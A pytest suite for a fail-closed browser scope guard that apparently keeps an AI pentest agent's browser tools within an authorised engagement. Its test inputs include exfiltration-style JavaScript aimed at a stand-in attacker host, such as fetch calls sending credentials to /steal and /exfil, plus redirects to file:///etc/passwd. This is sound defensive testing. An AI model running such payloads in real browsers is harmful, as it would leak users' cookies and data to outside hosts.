"""Regression tests for fail-closed browser scope enforcement (issue #57).

Covers the four acceptance criteria: redirects/subresources checked before
network access; forms, JavaScript navigation, history changes and WebSockets
cannot escape scope; explicit first-request behavior and limitations; and
allowed in-scope flows versus rejected out-of-scope transitions.
"""

from __future__ import annotations

from pathlib import Path

import pytest

from plugins.violin_guard.gates.browser_scope import (
    ALLOWED_BROWSER_SCHEMES,
    BROWSER_SCOPED_TOOLS,
    build_scope_policy,
    check_browser_post_result,
    check_browser_pre_call,
    check_browser_transition,
    validate_browser_url,
)

IN_SCOPE = "https://allowed.example"
EXCLUDED = "https://excluded.example"
EVIL = "https://attacker.example"

_SCOPE = """targets:
  ip_addresses: [10.10.10.10]
  cidrs: [2001:db8::/32]
  domains: [allowed.example, '*.wild.example']
  in_scope_urls: [https://app.allowed.example]
assessment_hosts:
  callback_hosts: [10.10.14.5]
exclusions:
  ip_addresses: [10.10.10.99]
  domains: [excluded.example]
authorized_parties: [test owner]
authorisation:
  confirmed: true
rules_of_engagement:
  allowed_actions: [exploitation]
engagement:
  date: "2026-07-13"
"""


@pytest.fixture
def eng(tmp_path: Path) -> Path:
    """A valid engagement directory with scope/scope.yaml."""
    (tmp_path / "scope").mkdir()
    (tmp_path / "scope" / "scope.yaml").write_text(_SCOPE, encoding="utf-8")
    return tmp_path


def _assert_allowed(error: str | None) -> None:
    assert error is None, error


def _assert_blocked(error: str | None, *needles: str) -> None:
    assert error is not None
    lowered = error.lower()
    assert any(needle.lower() in lowered for needle in needles), error


# --------------------------------------------------------------------------- #
# Tool surface
# --------------------------------------------------------------------------- #


def test_browser_scoped_tools_cover_the_navigation_surface() -> None:
    required = {
        "browser_exec",
        "browser_cdp",
        "browser_dialog",
        "browser_vault",
        "browser_vault_list",
        "browser_vault_unlock",
        "browser_vault_fill",
        "browser_vault_save_login",
        "browser_vault_enter_code",
        "browser_navigate",
        "browser_click",
        "browser_type",
        "browser_select",
        "browser_scroll",
        "browser_press",
        "browser_vision",
        "browser_console",
        "browser_back",
        "browser_evaluate",
        "browser_snapshot",
        "browser_get_images",
    }
    assert required <= BROWSER_SCOPED_TOOLS
    assert {"http", "https", "ws", "wss"} == set(ALLOWED_BROWSER_SCHEMES)


def test_current_hermes_browser_tools_are_gated_pre_call(eng: Path) -> None:
    _assert_blocked(
        check_browser_pre_call(
            "browser_cdp",
            {"method": "Page.navigate", "params": {"url": EVIL + "/steal"}},
            str(eng),
        ),
        "out of scope",
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_cdp",
            {"method": "Target.createTarget", "params": {}},
            str(eng),
        ),
        "requires an explicit in-scope url",
    )
    _assert_allowed(
        check_browser_pre_call(
            "browser_cdp",
            {"method": "Page.navigate", "params": {"url": IN_SCOPE + "/ok"}},
            str(eng),
        )
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_vault",
            {"host": "attacker.example"},
            str(eng),
        ),
        "out of scope",
    )
    _assert_allowed(
        check_browser_pre_call(
            "browser_vault",
            {"host": "allowed.example"},
            str(eng),
        )
    )
    _assert_blocked(
        check_browser_pre_call("browser_dialog", {"action": "accept"}, ""),
        "unavailable",
    )
    _assert_allowed(check_browser_pre_call("browser_dialog", {"action": "accept"}, str(eng)))


def test_hermes_vault_and_pinned_tools_scope_enforcement(eng: Path) -> None:
    # browser_vault(action="list", target="browser") must not be falsely blocked
    # by generic "action"/"target" URL extraction, while still requiring scope.
    _assert_allowed(
        check_browser_pre_call(
            "browser_vault",
            {"action": "list", "target": "browser"},
            str(eng),
        )
    )
    _assert_allowed(
        check_browser_pre_call(
            "browser_vault",
            {"action": "fill", "target": "preview", "url": IN_SCOPE + "/login"},
            str(eng),
        )
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_vault",
            {"action": "list", "target": "browser"},
            "",
        ),
        "unavailable",
    )
    for field, bad_val in (
        ("url", EVIL + "/login"),
        ("origin", EVIL),
        ("host", "attacker.example"),
        ("domain", "attacker.example"),
        ("site", "attacker.example"),
    ):
        _assert_blocked(
            check_browser_pre_call(
                "browser_vault",
                {"action": "fill", "target": "browser", field: bad_val},
                str(eng),
            ),
            "out of scope",
        )

    # Pinned browser_vault_* tools remain scoped and validate explicit destinations.
    _assert_allowed(
        check_browser_pre_call(
            "browser_vault_fill",
            {"target": "browser", "url": IN_SCOPE + "/login"},
            str(eng),
        )
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_vault_fill",
            {"target": "browser", "url": EVIL + "/login"},
            str(eng),
        ),
        "out of scope",
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_vault_fill",
            {"host": "attacker.example"},
            str(eng),
        ),
        "out of scope",
    )
    _assert_blocked(
        check_browser_pre_call("browser_vault_fill", {"target": "browser"}, ""),
        "unavailable",
    )

    # browser_console extracts JS targets from expression.
    _assert_blocked(
        check_browser_pre_call(
            "browser_console",
            {"expression": f"fetch('{EVIL}/x')"},
            str(eng),
        ),
        "out of scope",
    )
    _assert_allowed(
        check_browser_pre_call(
            "browser_console",
            {"expression": f"fetch('{IN_SCOPE}/x')"},
            str(eng),
        )
    )
    _assert_allowed(check_browser_pre_call("browser_console", {"expression": "1 + 1"}, str(eng)))
    _assert_blocked(
        check_browser_pre_call("browser_console", {"expression": "1 + 1"}, ""),
        "unavailable",
    )

    # browser_press and browser_vision require engagement scope and quarantine bad output.
    _assert_allowed(check_browser_pre_call("browser_press", {"key": "Enter"}, str(eng)))
    _assert_blocked(check_browser_pre_call("browser_press", {"key": "Enter"}, ""), "unavailable")
    _assert_allowed(check_browser_pre_call("browser_vision", {"question": "status?"}, str(eng)))
    _assert_blocked(
        check_browser_pre_call("browser_vision", {"question": "status?"}, ""),
        "unavailable",
    )
    _assert_blocked(
        check_browser_post_result("browser_vision", {"final_url": EVIL + "/leak"}, str(eng)),
        "quarantin",
    )


# --------------------------------------------------------------------------- #
# AC1/AC: allowed in-scope flows
# --------------------------------------------------------------------------- #


def test_allowed_initial_navigation(eng: Path) -> None:
    _assert_allowed(check_browser_pre_call("browser_navigate", {"url": IN_SCOPE + "/"}, str(eng)))
    _assert_allowed(validate_browser_url(eng, IN_SCOPE + "/", context="navigation"))


def test_allowed_in_scope_redirect(eng: Path) -> None:
    _assert_allowed(
        check_browser_transition(
            eng, destination_url=IN_SCOPE + "/next", kind="redirect", origin_url=IN_SCOPE + "/"
        )
    )


def test_allowed_in_scope_subresource(eng: Path) -> None:
    _assert_allowed(
        check_browser_transition(eng, destination_url=IN_SCOPE + "/app.js", kind="subresource")
    )


def test_allowed_in_scope_form_submit(eng: Path) -> None:
    _assert_allowed(check_browser_transition(eng, destination_url=IN_SCOPE + "/login", kind="form"))
    _assert_allowed(
        check_browser_transition(
            eng, destination_url="/login", kind="form", origin_url=IN_SCOPE + "/"
        )
    )


def test_allowed_in_scope_js_navigation(eng: Path) -> None:
    _assert_allowed(
        check_browser_transition(eng, destination_url=IN_SCOPE + "/dash", kind="js_navigation")
    )
    _assert_allowed(
        check_browser_pre_call("browser_exec", {"code": f"goto_url('{IN_SCOPE}/dash')"}, str(eng))
    )


def test_allowed_in_scope_history_changes(eng: Path) -> None:
    for fn in ("pushState", "replaceState"):
        _assert_allowed(
            check_browser_transition(
                eng,
                destination_url="/step",
                kind="history",
                origin_url=IN_SCOPE + "/",
            )
        )
        _assert_allowed(
            check_browser_pre_call(
                "browser_evaluate",
                {"script": f"history.{fn}({{}}, '', '{IN_SCOPE}/step')"},
                str(eng),
            )
        )


def test_allowed_in_scope_websocket(eng: Path) -> None:
    for url in ("ws://allowed.example/socket", "wss://allowed.example/socket"):
        _assert_allowed(validate_browser_url(eng, url, context="websocket"))
        _assert_allowed(check_browser_transition(eng, destination_url=url, kind="websocket"))
    _assert_allowed(
        check_browser_pre_call(
            "browser_exec",
            {"code": "new WebSocket('wss://allowed.example/socket')"},
            str(eng),
        )
    )


def test_wildcard_and_cidr_members_are_in_scope(eng: Path) -> None:
    _assert_allowed(validate_browser_url(eng, "https://api.wild.example/"))
    _assert_allowed(validate_browser_url(eng, "http://10.10.10.10/"))
    _assert_allowed(validate_browser_url(eng, "http://[2001:db8::5]/"))
    _assert_blocked(validate_browser_url(eng, "https://wild.example/"), "out of scope", "scope")


# --------------------------------------------------------------------------- #
# AC: rejected out-of-scope & excluded transitions
# --------------------------------------------------------------------------- #


def test_rejected_out_of_scope_redirect(eng: Path) -> None:
    _assert_blocked(
        check_browser_transition(eng, destination_url=EVIL + "/x", kind="redirect"),
        "out of scope",
    )


def test_rejected_out_of_scope_subresource(eng: Path) -> None:
    _assert_blocked(
        check_browser_transition(eng, destination_url=EVIL + "/a.js", kind="subresource"),
        "out of scope",
    )


def test_rejected_cross_origin_form_action(eng: Path) -> None:
    _assert_blocked(
        check_browser_transition(eng, destination_url=EVIL + "/post", kind="form"),
        "out of scope",
    )


def test_rejected_js_window_location_escape(eng: Path) -> None:
    _assert_blocked(
        check_browser_pre_call(
            "browser_exec", {"code": f"window.location = '{EVIL}/steal'"}, str(eng)
        ),
        "out of scope",
    )


def test_rejected_history_replace_state_origin_escape(eng: Path) -> None:
    _assert_blocked(
        check_browser_pre_call(
            "browser_evaluate",
            {"script": f"history.replaceState({{}}, '', '{EVIL}/x')"},
            str(eng),
        ),
        "out of scope",
    )
    # A relative path is only safe against an in-scope origin.
    _assert_blocked(
        check_browser_transition(
            eng, destination_url="/admin", kind="history", origin_url=EVIL + "/"
        ),
        "out of scope",
    )


def test_rejected_out_of_scope_websocket_endpoint(eng: Path) -> None:
    _assert_blocked(
        check_browser_transition(eng, destination_url="wss://evil.example/ws", kind="websocket"),
        "out of scope",
    )


@pytest.mark.parametrize(
    "url",
    ["javascript:alert(1)", "file:///etc/passwd", "ftp://allowed.example/x", "data:text/html,x"],
)
def test_rejected_escape_schemes(eng: Path, url: str) -> None:
    _assert_blocked(validate_browser_url(eng, url), "scheme")


def test_excluded_host_is_rejected_even_when_listed_elsewhere(eng: Path) -> None:
    _assert_blocked(validate_browser_url(eng, EXCLUDED + "/"), "out of scope")
    _assert_blocked(
        check_browser_transition(eng, destination_url=EXCLUDED + "/r", kind="redirect"),
        "out of scope",
    )


def test_missing_scope_fails_closed(tmp_path: Path) -> None:
    empty = tmp_path / "no-scope"
    empty.mkdir()
    _assert_blocked(validate_browser_url(empty, IN_SCOPE + "/"), "unavailable", "scope")
    _assert_blocked(
        check_browser_pre_call("browser_navigate", {"url": IN_SCOPE + "/"}, str(empty)),
        "unavailable",
    )
    _assert_blocked(
        check_browser_pre_call("browser_navigate", {"url": IN_SCOPE + "/"}, ""),
        "unavailable",
    )


def test_invalid_scope_fails_closed(tmp_path: Path) -> None:
    invalid = tmp_path / "bad-scope"
    (invalid / "scope").mkdir(parents=True)
    # Missing authorisation/confirmed and required sections.
    (invalid / "scope" / "scope.yaml").write_text(
        "targets:\n  domains: [allowed.example]\n", encoding="utf-8"
    )
    _assert_blocked(validate_browser_url(invalid, IN_SCOPE + "/"), "unavailable", "scope")
    _assert_blocked(
        check_browser_pre_call("browser_navigate", {"url": IN_SCOPE + "/"}, str(invalid)),
        "invalid",
    )


# --------------------------------------------------------------------------- #
# AC: pre-call validation per tool
# --------------------------------------------------------------------------- #


def test_pre_call_validates_browser_navigate(eng: Path) -> None:
    _assert_allowed(check_browser_pre_call("browser_navigate", {"url": IN_SCOPE + "/"}, str(eng)))
    _assert_blocked(
        check_browser_pre_call("browser_navigate", {"url": EVIL + "/"}, str(eng)), "out of scope"
    )
    _assert_blocked(
        check_browser_pre_call("browser_navigate", {"url": "javascript:alert(1)"}, str(eng)),
        "scheme",
    )


def test_pre_call_validates_browser_exec(eng: Path) -> None:
    _assert_allowed(
        check_browser_pre_call("browser_exec", {"code": f"new_tab('{IN_SCOPE}/x')"}, str(eng))
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_exec",
            {"code": f"fetch('{EVIL}/steal', {{credentials:'include'}})"},
            str(eng),
        ),
        "out of scope",
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_exec", {"code": "new WebSocket('ws://evil.example/ws')"}, str(eng)
        ),
        "out of scope",
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_exec", {"code": "document.location = 'file:///etc/passwd'"}, str(eng)
        ),
        "scheme",
    )


def test_pre_call_validates_browser_evaluate(eng: Path) -> None:
    _assert_allowed(
        check_browser_pre_call(
            "browser_evaluate", {"script": f"location.href = '{IN_SCOPE}/ok'"}, str(eng)
        )
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_evaluate", {"script": f"location.assign('{EVIL}/x')"}, str(eng)
        ),
        "out of scope",
    )


def test_pre_call_checks_form_action_and_nav_args_on_click_type_select(eng: Path) -> None:
    for tool in ("browser_click", "browser_type", "browser_select"):
        _assert_allowed(check_browser_pre_call(tool, {"selector": "#go"}, str(eng)))
        _assert_blocked(
            check_browser_pre_call(tool, {"selector": "#go", "href": EVIL}, str(eng)),
            "out of scope",
        )
        _assert_blocked(
            check_browser_pre_call(tool, {"selector": "#go", "form_action": EVIL}, str(eng)),
            "out of scope",
        )


def test_pre_call_ignores_non_browser_tools(eng: Path) -> None:
    _assert_allowed(check_browser_pre_call("terminal", {"command": "curl " + EVIL}, str(eng)))
    _assert_allowed(check_browser_pre_call("violin_exec", {"command": "nmap x"}, str(eng)))


def test_pre_call_blocks_browser_tool_without_any_scope(eng: Path) -> None:
    # First-request behavior: no URL argument still requires a loaded scope.
    _assert_blocked(
        check_browser_pre_call("browser_click", {"selector": "#go"}, str(eng / "missing")),
        "unavailable",
    )


# --------------------------------------------------------------------------- #
# AC: post-result quarantine
# --------------------------------------------------------------------------- #


def test_post_result_quarantines_unexpected_redirect(eng: Path) -> None:
    result = {"url": IN_SCOPE + "/", "redirect_chain": [IN_SCOPE + "/a", EVIL + "/b"]}
    _assert_blocked(check_browser_post_result("browser_navigate", result, str(eng)), "quarantin")


def test_post_result_quarantines_unexpected_subresource(eng: Path) -> None:
    result = {"subresources": [IN_SCOPE + "/ok.js", EVIL + "/beacon.js"]}
    _assert_blocked(check_browser_post_result("browser_exec", result, str(eng)), "quarantin")


def test_post_result_quarantines_out_of_scope_websocket_and_form(eng: Path) -> None:
    _assert_blocked(
        check_browser_post_result(
            "browser_exec", {"websocket_urls": ["wss://evil.example/ws"]}, str(eng)
        ),
        "quarantin",
    )
    _assert_blocked(
        check_browser_post_result("browser_navigate", {"form_action": EVIL + "/post"}, str(eng)),
        "quarantin",
    )


def test_post_result_passes_clean_in_scope_output(eng: Path) -> None:
    result = {
        "url": IN_SCOPE + "/",
        "final_url": IN_SCOPE + "/home",
        "redirect_chain": [IN_SCOPE + "/a", IN_SCOPE + "/home"],
        "subresources": [IN_SCOPE + "/app.js"],
        "websocket_urls": ["wss://allowed.example/ws"],
    }
    _assert_allowed(check_browser_post_result("browser_navigate", result, str(eng)))


def test_post_result_missing_scope_fails_closed(eng: Path) -> None:
    _assert_blocked(
        check_browser_post_result("browser_navigate", {"url": IN_SCOPE + "/"}, ""),
        "unavailable",
    )


# --------------------------------------------------------------------------- #
# AC: first-request behavior and limitation contract
# --------------------------------------------------------------------------- #


def test_transition_requires_known_kind(eng: Path) -> None:
    _assert_blocked(
        check_browser_transition(eng, destination_url=IN_SCOPE + "/", kind="teleport"),
        "unknown transition kind",
    )


def test_websocket_kind_rejects_web_scheme(eng: Path) -> None:
    _assert_blocked(
        check_browser_transition(eng, destination_url=IN_SCOPE + "/", kind="websocket"),
        "not permitted",
    )


def test_relative_destination_without_origin_is_blocked(eng: Path) -> None:
    _assert_blocked(validate_browser_url(eng, "/relative/path"), "relative")


def test_scope_policy_helper_is_fail_closed_and_reuses_hosts(eng: Path) -> None:
    policy = build_scope_policy(str(eng))
    assert policy["ok"] is True
    assert "allowed.example" in policy["allowed_hosts"]
    assert "excluded.example" in policy["excluded_hosts"]
    assert "__violinScopeGuard" in policy["javascript"]
    assert set(policy["schemes"]) == {"http:", "https:", "ws:", "wss:"}

    denied = build_scope_policy(str(eng / "missing"))
    assert denied["ok"] is False
    assert denied["allowed_hosts"] == []


def test_module_documents_owner_first_request_and_limitations() -> None:
    from plugins.violin_guard.gates import browser_scope

    doc = browser_scope.__doc__ or ""
    assert "Enforcement owner" in doc
    assert "First-request behavior" in doc
    assert "Limitations" in doc
    # The documented server-side-redirect limitation and runtime interception.
    lowered = doc.lower()
    assert "redirect" in lowered
    assert "interception" in lowered or "interceptor" in lowered
    # Enforcement owners named.
    assert "check_browser_pre_call" in doc
    assert "check_browser_post_result" in doc


def test_all_scoped_browser_tools_require_turn_binding_and_ignore_spoofed_session_id(
    eng: Path,
) -> None:
    from plugins.violin_guard import hooks
    from plugins.violin_guard.core.engagement import bootstrap

    hooks._record_session_engagement("real-session", eng)
    bootstrap.init_engagement(eng, host="allowed.example")
    ptt_path = eng / "state" / "ptt.md"
    ptt_path.write_text(
        ptt_path.read_text(encoding="utf-8").replace("| PT-010 | [ ] |", "| PT-010 | [~] |"),
        encoding="utf-8",
    )

    tools = (
        "browser_evaluate",
        "browser_evaluate_js",
        "browser_new_tab",
        "browser_tab",
        "browser_get_html",
        "browser_get_network",
        "browser_go_back",
        "browser_go_forward",
        "browser_forward",
        "browser_run_code",
        "mcp__playwright__browser_navigate",
        "mcp__playwright__browser_evaluate",
        "BROWSER_EVALUATE",
        "desktop_preview",
        "drive_preview",
        "computer_use",
    )
    for tool_name in tools:
        # Spoofed args.session_id without hook session_id must not resolve engagement.
        no_eng = hooks._pre_tool_call_hook(
            tool_name,
            {"url": IN_SCOPE, "session_id": "real-session"},
        )
        assert no_eng is not None and no_eng["action"] == "block", tool_name
        assert "associated" in no_eng["message"].lower(), no_eng["message"]

        # With explicit eng_dir and active task, missing hook session_id hits _check_turn_binding.
        no_hook_sid = hooks._pre_tool_call_hook(
            tool_name,
            {"eng_dir": str(eng), "session_id": "real-session", "expression": "1+1"},
        )
        assert no_hook_sid is not None and no_hook_sid["action"] == "block", tool_name
        assert "runtime session identity is unavailable" in no_hook_sid["message"], tool_name

        # With runtime session_id but no bound skill receipt, _check_turn_binding still blocks.
        unbound = hooks._pre_tool_call_hook(
            tool_name,
            {"eng_dir": str(eng), "url": IN_SCOPE},
            session_id="real-session",
        )
        assert unbound is not None and unbound["action"] == "block", tool_name
        assert "select and prepare a routed skill first" in unbound["message"], tool_name


def test_browser_evaluate_inspects_expression_and_function_and_mcp_prefix(eng: Path) -> None:
    _assert_blocked(
        check_browser_pre_call(
            "browser_evaluate",
            {"expression": f"window.location = '{EVIL}/exfil'"},
            str(eng),
        ),
        "out of scope",
    )
    _assert_blocked(
        check_browser_pre_call(
            "mcp__playwright__browser_evaluate",
            {"function": f"() => fetch('{EVIL}/leak')"},
            str(eng),
        ),
        "out of scope",
    )
    _assert_blocked(
        check_browser_pre_call(
            "desktop_preview",
            {"action": "open", "url": f"{EVIL}/preview"},
            str(eng),
        ),
        "out of scope",
    )
    _assert_allowed(
        check_browser_pre_call(
            "desktop_preview",
            {"action": "open", "url": f"{IN_SCOPE}/preview"},
            str(eng),
        )
    )


def test_post_result_quarantines_nested_hermes_v107_browser_exec_and_cdp_shapes(eng: Path) -> None:
    _assert_blocked(
        check_browser_post_result(
            "browser_exec",
            {"success": True, "exit_code": 0, "output": f"Redirected to {EVIL}/sso"},
            str(eng),
        ),
        "quarantined",
    )
    _assert_blocked(
        check_browser_post_result(
            "browser_cdp",
            {
                "success": True,
                "method": "Page.getNavigationHistory",
                "result": {"entries": [{"url": f"{EVIL}/steal"}]},
            },
            str(eng),
        ),
        "quarantined",
    )
    _assert_blocked(
        check_browser_post_result(
            "mcp__playwright__browser_navigate",
            {"url": f"{EVIL}/mcp"},
            str(eng),
        ),
        "quarantined",
    )
    _assert_allowed(
        check_browser_post_result(
            "browser_exec",
            {"success": True, "exit_code": 0, "output": f"Loaded {IN_SCOPE}/dashboard"},
            str(eng),
        )
    )


def test_malformed_urls_fail_closed_across_transition_and_pre_call(eng: Path) -> None:
    _assert_blocked(
        check_browser_transition(eng, destination_url="http://[::1", kind="redirect"),
        "invalid",
        "unparsable",
        "malformed",
        "url",
    )
    _assert_blocked(
        check_browser_pre_call("browser_vault", {"host": "http://[::1"}, str(eng)),
        "malformed",
        "invalid",
    )
    _assert_blocked(
        check_browser_pre_call(
            "browser_cdp",
            {"method": "Page.navigate", "params": {"url": "http://[::1"}},
            str(eng),
        ),
        "malformed",
        "invalid",
        "could not be resolved",
    )
    _assert_blocked(
        check_browser_pre_call("browser_console", {"expression": "http://[::1"}, str(eng)),
        "malformed",
        "invalid",
        "could not be resolved",
        "has no host",
    )


def test_post_result_quarantines_mcp_list_blocks_and_excessive_nesting(eng: Path) -> None:
    _assert_blocked(
        check_browser_post_result(
            "mcp__playwright__browser_snapshot",
            [{"type": "text", "text": f"Navigated to {EVIL}/admin"}],
            str(eng),
        ),
        "quarantined",
    )
    _assert_blocked(
        check_browser_post_result(
            "browser_exec",
            f'[{{"output": "Navigated to {EVIL}/leak"}}]',
            str(eng),
        ),
        "quarantined",
    )
    _assert_blocked(
        check_browser_post_result(
            "browser_exec",
            f'[{{"url": "{EVIL}/leak"}}]',
            str(eng),
        ),
        "quarantined",
    )
    deep: dict[str, object] = {"url": IN_SCOPE}
    for _ in range(10):
        deep = {"nested": deep}
    _assert_blocked(
        check_browser_post_result("browser_exec", deep, str(eng)),
        "nesting exceeded",
    )
    _assert_blocked(
        check_browser_pre_call(
            "mcp__playwright__browser_eval",
            {"expression": f"fetch('{EVIL}/exfil')"},
            str(eng),
        ),
        "out of scope",
    )


def test_post_result_allows_in_scope_html_with_relative_links_svg_xmlns_and_passive_hrefs(
    eng: Path,
) -> None:
    html_doc = (
        '<a href="/login">Login</a>'
        '<a href="#main">Skip</a>'
        '<form action="/pay"></form>'
        '<svg xmlns="http://www.w3.org/2000/svg"></svg>'
        '<a href="https://github.com/org/repo">GitHub</a>'
    )
    _assert_allowed(
        check_browser_post_result(
            "browser_get_html",
            {"url": f"{IN_SCOPE}/", "html": html_doc},
            str(eng),
        )
    )
    _assert_allowed(
        check_browser_post_result(
            "browser_snapshot",
            {"url": f"{IN_SCOPE}/", "snapshot": html_doc},
            str(eng),
        )
    )
    _assert_allowed(
        check_browser_post_result(
            "browser_exec",
            {"success": True, "output": '<a href="/account">Account</a>'},
            str(eng),
        )
    )
    _assert_allowed(
        check_browser_post_result(
            "browser_navigate",
            {"url": f"{IN_SCOPE}/", "redirect_chain": ["/login"]},
            str(eng),
        )
    )


def test_pre_call_allows_enum_action_on_computer_use_and_browser_tab_but_blocks_urls(
    eng: Path,
) -> None:
    _assert_allowed(check_browser_pre_call("computer_use", {"action": "screenshot"}, str(eng)))
    _assert_allowed(check_browser_pre_call("browser_tab", {"action": "list"}, str(eng)))
    _assert_allowed(check_browser_pre_call("browser_click", {"action": "click"}, str(eng)))
    _assert_blocked(
        check_browser_pre_call("computer_use", {"action": f"{EVIL}/x"}, str(eng)),
        "out of scope",
    )
    _assert_blocked(
        check_browser_pre_call("browser_tab", {"action": f"{EVIL}/x"}, str(eng)),
        "out of scope",
    )


def test_about_blank_requires_valid_scope_first(eng: Path, tmp_path: Path) -> None:
    _assert_allowed(validate_browser_url(eng, "about:blank"))
    _assert_allowed(check_browser_transition(eng, destination_url="about:blank", kind="navigation"))
    missing = tmp_path / "no-scope-blank"
    missing.mkdir()
    _assert_blocked(validate_browser_url(missing, "about:blank"), "unavailable", "scope")
    _assert_blocked(
        check_browser_transition(missing, destination_url="about:blank", kind="navigation"),
        "unavailable",
        "scope",
    )


def test_post_result_quarantines_expanded_url_keys_and_non_passive_strings(eng: Path) -> None:
    for key in (
        "target_url",
        "frame_url",
        "document_url",
        "redirect_url",
        "request_url",
        "response_url",
        "href",
        "origin",
        "endpoint",
        "destination",
        "next_page",
    ):
        _assert_blocked(
            check_browser_post_result("browser_exec", {key: f"{EVIL}/leak"}, str(eng)),
            "quarantined",
        )
    for ws_key in ("ws_url", "websocket_url"):
        _assert_blocked(
            check_browser_post_result("browser_exec", {ws_key: "wss://evil.example/ws"}, str(eng)),
            "quarantined",
        )
    # Passive DOM fields stay exempt even with external passive links.
    for passive_key in (
        "html",
        "snapshot",
        "dom",
        "body",
        "inner_html",
        "outer_html",
        "page_source",
    ):
        _assert_allowed(
            check_browser_post_result(
                "browser_get_html",
                {"url": f"{IN_SCOPE}/", passive_key: '<a href="https://github.com/org/repo">x</a>'},
                str(eng),
            )
        )
    # Nested structured objects under passive DOM keys are still inspected.
    _assert_blocked(
        check_browser_post_result(
            "browser_snapshot",
            {"url": f"{IN_SCOPE}/", "snapshot": {"current_url": f"{EVIL}/steal"}},
            str(eng),
        ),
        "quarantined",
    )


def test_scope_policy_includes_url_and_path_exclusions_with_boundary_matching(
    tmp_path: Path,
) -> None:
    (tmp_path / "scope").mkdir()
    scope_with_exclusions = _SCOPE.replace(
        "  domains: [excluded.example]\n",
        "  domains: [excluded.example]\n"
        "  urls: [https://allowed.example/logout]\n"
        "  paths: [/admin]\n",
    )
    (tmp_path / "scope" / "scope.yaml").write_text(scope_with_exclusions, encoding="utf-8")
    policy = build_scope_policy(str(tmp_path))
    assert policy["ok"] is True
    assert policy["excluded_urls"] == ["https://allowed.example/logout"]
    assert policy["excluded_paths"] == ["/admin"]
    assert "EXCLUDED_URLS" in policy["javascript"]
    assert "EXCLUDED_PATHS" in policy["javascript"]
    assert "pathMatchesExclusion" in policy["javascript"]

    missing_policy = build_scope_policy(str(tmp_path / "missing"))
    assert missing_policy["ok"] is False
    assert missing_policy["excluded_urls"] == []
    assert missing_policy["excluded_paths"] == []
